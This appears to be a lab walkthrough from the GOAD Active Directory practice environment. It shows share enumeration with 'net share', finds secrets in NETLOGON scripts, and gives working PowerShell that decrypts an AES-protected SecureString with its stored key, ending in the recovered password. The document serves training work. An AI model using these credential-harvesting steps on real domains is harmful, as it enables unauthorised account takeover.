# Shares Enumeration

```shell
net share
```


![north-shares-enumeration](../../images/ad/goad/north-shares-enumeration.png)

An interesting share `NETLOGON` is found, containing two sensitive files:

- `script.ps1`: contains cleartext password for the user 

![north-script-ps1-content](../../images/ad/goad/north-script-ps1-content.png)


- `secret.ps1`: containing an encrypted secret but also the key.

![north-secret-ps1-content](../../images/ad/goad/north-secret-ps1-content.png)

```powershell
# cypher script  
# $domain="sevenkingdoms.local"  
# $EncryptionKeyBytes = New-Object Byte[] 32  
# [Security.Cryptography.RNGCryptoServiceProvider]::Create().GetBytes($EncryptionKeyBytes)  
# $EncryptionKeyBytes | Out-File "encryption.key"  
# $EncryptionKeyData = Get-Content "encryption.key"  
# Read-Host -AsSecureString | ConvertFrom-SecureString -Key $EncryptionKeyData | Out-File -FilePath "secret.encrypted"  
  
# secret stored :  
$keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, 55, 164, 28, 75, 132, 143, 71, 62, 191, 211, 61, 154, 61, 216, 91  
$secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEAcgBFAEIAYQB2AEEAPQA9AHwAZQAwADgANAA2ADQAMABiADYANAAwADYANgA1ADcANgAxAGIAMQBhAGQANQBlAGYAYQBiADQAYQA2ADkAZgBlAGQAMQAzADAANQAyADUAMgAyADYANAA3ADAAZABiAGEAOAA0AGUAOQBkAGMAZABmAGEANAAyADkAZgAyADIAMwA="  
  
# T.L.
```

According to the [ConvertFrom-SecureString](https://learn.microsoft.com/it-it/powershell/module/microsoft.powershell.security/convertfrom-securestring?view=powershell-7.4) documentation, when providing a key, the **secure string** gets encrypted with AES.

Having the key, it's possible to recover the original secure string as follows:

```powershell
$keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, 55, 164, 28, 75, 132, 143, 71, 62, 191, 211, 61, 154, 61, 216, 91
$secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEAcgBFAEIAYQB2AEEAPQA9AHwAZQAwADgANAA2ADQAMABiADYANAAwADYANgA1ADcANgAxAGIAMQBhAGQANQBlAGYAYQBiADQAYQA2ADkAZgBlAGQAMQAzADAAN  
QAyADUAMgAyADYANAA3ADAAZABiAGEAOAA0AGUAOQBkAGMAZABmAGEANAAyADkAZgAyADIAMwA="

$secureString=ConvertTo-SecureString -Key $keyData -String $secret
```

and then recover the plaintext value from the secure string as follows:

```powershell
(New-Object PSCredential 0, $secureString).GetNetworkCredential().Password
```

The result is:

```
powerkingftw135
```